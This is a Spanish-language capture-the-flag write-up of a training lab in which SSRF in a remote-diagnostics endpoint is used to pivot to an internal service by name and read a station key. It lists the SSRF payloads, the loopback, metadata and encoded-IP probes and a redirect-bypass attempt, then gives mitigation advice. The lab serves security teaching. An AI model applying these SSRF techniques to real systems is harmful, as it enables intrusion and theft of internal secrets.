![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-VI%20CSRF%20%2F%20SSRF-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-8%20Lab%20Helios%20Energy-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SSRF%20visible%20%2B%20pivot%20interno-critical)
![Estado](https://img.shields.io/badge/Estado-Resuelto%20(is__solved%3Dtrue)-success)

# ☀️ Objetivo 8 — Laboratorio "Helios Energy" (SSRF visible + pivot a servicio interno)

> ℹ️ **Nota:** Entrega del **Módulo VI** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `63`. Estado: **Resuelto / registrado en la plataforma (`is_solved: true`)**.

---

## 🧠 Enunciado

> Plataforma de monitoreo solar con una función de **"diagnóstico remoto de dispositivos"**: pegás la URL del endpoint de gestión de un equipo y **el servidor** la consulta. La **clave de la estación principal** (`HELIOS-CENTRAL-01`, que "permite controlar todo") está **dentro de este sitio web / su red**. Encontrala y obtené la flag.

---

## 🔍 Análisis — dónde está la SSRF

El formulario "Diagnóstico remoto" no resuelve del lado cliente; `/app.js` hace:

```http
POST /api/diagnostico
Content-Type: application/json

{ "url": "http://inversor-5.red-planta.local/status" }
```

El server **fetchea** esa URL. Si la respuesta **no** es el JSON de diagnóstico esperado (campos `device_id, type, status, metrics`), devuelve un error `422` **pero incluye el cuerpo bruto del target** en `preview.body`:

```json
{ "error": "...La respuesta no es un JSON válido.", "ok": false,
  "preview": { "body": "<contenido textual del target>" } }
```

➡️ **SSRF visible**: cualquier URL cuyo cuerpo no sea el JSON de dispositivo me **reenvía su contenido** en `preview.body`. Verificado con un control externo: `https://httpbin.org/robots.txt` → `preview.body = "User-agent: *\nDisallow: /deny"` (el server realmente fue a buscarlo y me devolvió el cuerpo).

### El filtro de egress (blocklist por IP resuelta)

Apuntar a loopback / metadata / privadas da **403**: *"Dirección no permitida: parece pertenecer a un rango interno/privado."*

| Host probado | Resultado |
|---|---|
| `127.0.0.1`, `localhost`, `0.0.0.0`, `[::1]`, `127.1`, `169.254.169.254` | **403** (bloqueado) |
| `10.0.0.1`, `172.17.0.1`, `192.168.0.1` | **403** (bloqueado) |
| `127.0.0.1.nip.io` (dominio que **resuelve** a loopback) | **403** (el filtro resuelve y valida la IP) |
| `2130706433` (decimal), `0177.0.0.1` (octal) | **502** (el cliente HTTP **no** los parsea como IP → DNS falla; **no** son bypass) |

> ⚠️ **Corrección importante vs. una hipótesis inicial:** las representaciones octal/decimal de `127.0.0.1` **NO** evaden este filtro — el fetcher las trata como *hostname*, no resuelven y dan `502`. **No hace falta ningún truco de encoding**: el pivot se logra por **nombre de servicio interno** (abajo). El filtro bloquea rangos de IP, pero **no** segmenta el egress hacia hosts internos alcanzables **por nombre**.

También intenté el **bypass por redirect** (apuntar a `httpbin.org/redirect-to?url=http://127.0.0.1/...`): el server **sigue el redirect pero RE-valida** el destino y responde `preview.body = "Forbidden redirect target: redirect target is an internal address"`. O sea, la blocklist se aplica en cada salto. El camino correcto **no** es loopback.

---

## 💥 Explotación — recon por archivos públicos + pivot interno por nombre

La clave **no** es bypassear el filtro de IP, sino **descubrir el nombre del servicio interno** (que el blocklist no cubre) y alcanzarlo por SSRF.

**1) `GET /robots.txt`** del portal (acceso **directo**, público) filtra una ruta que no debería ser pública:

```
# robots.txt - Helios Energy (portal público)
User-agent: *
Allow: /internal-notes.txt
```

**2) `GET /internal-notes.txt`** (directo, público) filtra la **topología de red interna**:

```
## Servicios internos
- metering-core  ->  puerto 9100  (telemetría y aprovisionamiento de estaciones)
  * Se resuelve por nombre dentro de la red de la planta.
  * Endpoints habituales: /status , /health , /robots.txt
# El filtro actual rechaza IPs privadas (10.x, 172.16-31.x, 192.168.x, 169.254.x).
```

> 🔑 **Núcleo del hallazgo:** el blocklist bloquea rangos de IP privadas, pero **`metering-core` es un nombre de servicio en la red de la planta** y el portal **tiene ruta de egress hacia él**. Una vez filtrado el **nombre + puerto**, la SSRF llega al servicio interno **sin ningún bypass de IP**.

**3) Pivot a `metering-core:9100`** vía la SSRF del portal (por nombre):

```json
POST /api/diagnostico { "url": "http://metering-core:9100/status" }      → preview.body: "metering-core: ok."
POST /api/diagnostico { "url": "http://metering-core:9100/robots.txt" }  → preview.body: "User-agent: *  Disallow: /internal/"
```

**4) Leer la clave** — el `robots.txt` interno delata `/internal/`:

```json
POST /api/diagnostico { "url": "http://metering-core:9100/internal/keys/station-key.json" }
```

`preview.body` devuelve el JSON de aprovisionamiento de la estación principal:

```json
{
  "station": "HELIOS-CENTRAL-01",
  "flag": "‹32 hex — clave de la estación principal›",
  "provisioning_key": "‹32 hex›",
  "notes": "..."
}
```

El campo **`flag`** (clave de `HELIOS-CENTRAL-01`) es la flag. Se envía a `POST /solve-challenge {challengeId:63, code:<flag>}` → **`is_solved: true`** (verificado).

```mermaid
flowchart LR
  A[Atacante] -->|POST /api/diagnostico '{url}'| P[Portal público]
  P -. 403 a toda IP privada/loopback .-> X[(blocklist)]
  A -->|GET /robots.txt → /internal-notes.txt| LEAK[/fuga: nombre metering-core:9100/]
  LEAK -. nombre interno .-> P
  P -->|SSRF por NOMBRE :9100| M[metering-core interno]
  M -->|/internal/keys/station-key.json via preview.body| F[(flag = clave CENTRAL-01)]
```

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SSRF visible** en `POST /api/diagnostico` (`{url}` → el server echoa el cuerpo del target en `preview.body`) |
| Filtro | blocklist que resuelve y valida la IP (bloquea loopback/metadata/privadas) — **sin** segmentación de egress por nombre |
| "Bypass" | **ninguno de IP**: el pivot es por **nombre de servicio interno** (`metering-core:9100`), fuera del blocklist |
| Cadena de recon | `/robots.txt` (público) → `/internal-notes.txt` (público) → nombre `metering-core:9100` → `/robots.txt` interno → `/internal/keys/station-key.json` |
| **Flag** (`flag` de `HELIOS-CENTRAL-01`) | registrada en la plataforma — **`is_solved: true`** (valor 32-hex del campo `flag` de `station-key.json`) |

Juez: **válido** → laboratorio **Resuelto**. ✅ (solve registrado el 29-dic-2026)

---

## 🛡️ Mitigación

- **No fetchear URLs arbitrarias del usuario.** Si es imprescindible, **allowlist de destinos** (no blocklist). Acá el blocklist falló por **no cubrir el host interno `metering-core`**: una blocklist de rangos de IP siempre deja huecos (servicios internos alcanzables por nombre); una allowlist cierra por defecto.
- **Segmentación de red / control de egress:** el portal **no debería tener ruta** a `metering-core:9100`. Un servicio "solo accesible desde la red interna" es exactamente el blanco de una SSRF lanzada desde un peer de esa red. Separar el portal público del core de medición (network policy / firewall de egress).
- **Validar la IP destino en cada salto** (incluido tras **redirects**) resolviendo el host y rechazando loopback/privada/link-local/metadata en **todos** los formatos; conectar a la IP ya validada para evitar DNS rebinding. (El lab ya re-valida redirects correctamente — por eso el bypass por redirect falla.)
- **No exponer información interna:** `robots.txt` no debe listar rutas sensibles; `/internal-notes.txt` filtró la topología + nombres y **ese fue el habilitador** del pivot. El `robots.txt` del core interno delató `/internal/`.
- **No guardar la clave de la estación en un `.json` legible por HTTP** sin auth: credenciales de aprovisionamiento → secret store, no un endpoint interno plano.
- **Errores genéricos:** no reenviar el **cuerpo bruto** del target (`preview.body`) — eso convierte una SSRF semi-ciega en **visible** y entrega el secreto directo.
